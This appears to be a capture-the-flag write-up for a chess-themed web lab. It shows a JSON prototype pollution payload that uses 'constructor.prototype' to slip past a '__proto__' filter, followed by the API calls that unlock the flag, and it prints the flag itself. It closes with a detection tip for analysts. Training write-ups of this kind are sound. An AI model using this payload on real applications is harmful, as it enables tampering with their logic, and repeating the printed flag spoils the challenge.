# Fools Mate, Revenge

**Category:** Web Security
**Date Completed:** 2026-12-23
**Room Link:** [FILL FROM LAB]

## Room Overview

A web challenge (port 3000) focused on bypassing improved client-side defenses using Prototype Pollution to unlock a chess-themed prize.

## Key Concepts Learned

- JavaScript Prototype Pollution
- Bypassing `__proto__` filters using `constructor.prototype`
- API state manipulation via JSON settings
- Resetting board state and invoking checkmate move

## Practical Answers / Notes

- Flag: `THM{pr0t0_p0lluted_th3_r3f3r33}`

## 🛠️ Commands & Steps Used

| # | Command / Action | Purpose / Result |
| :-: | :--- | :--- |
| 1 | `POST /api/settings` with JSON `{"theme":"forest","pieceSet":"classic","animationMs":180,"constructor":{"prototype":{"unlocked":true}}}` and `Cookie: sid=<YOUR_SID>` | Polluted `Object.prototype.unlocked = true` |
| 2 | `POST /api/reset` with session cookie | Reset the board state |
| 3 | `POST /api/move` with `{"from":"a1","to":"a8"}` | Triggered checkmate flow and returned the flag |

## Tools Used

- HTTP client / Burp Suite
- Web browser

## SOC Analyst Perspective (Key Takeaways)

Prototype pollution can bypass application logic server-side even when input validation blocks `__proto__`; SOC analysts should monitor unusual JSON payloads containing `constructor`/`prototype` keys and abnormal API call sequences.
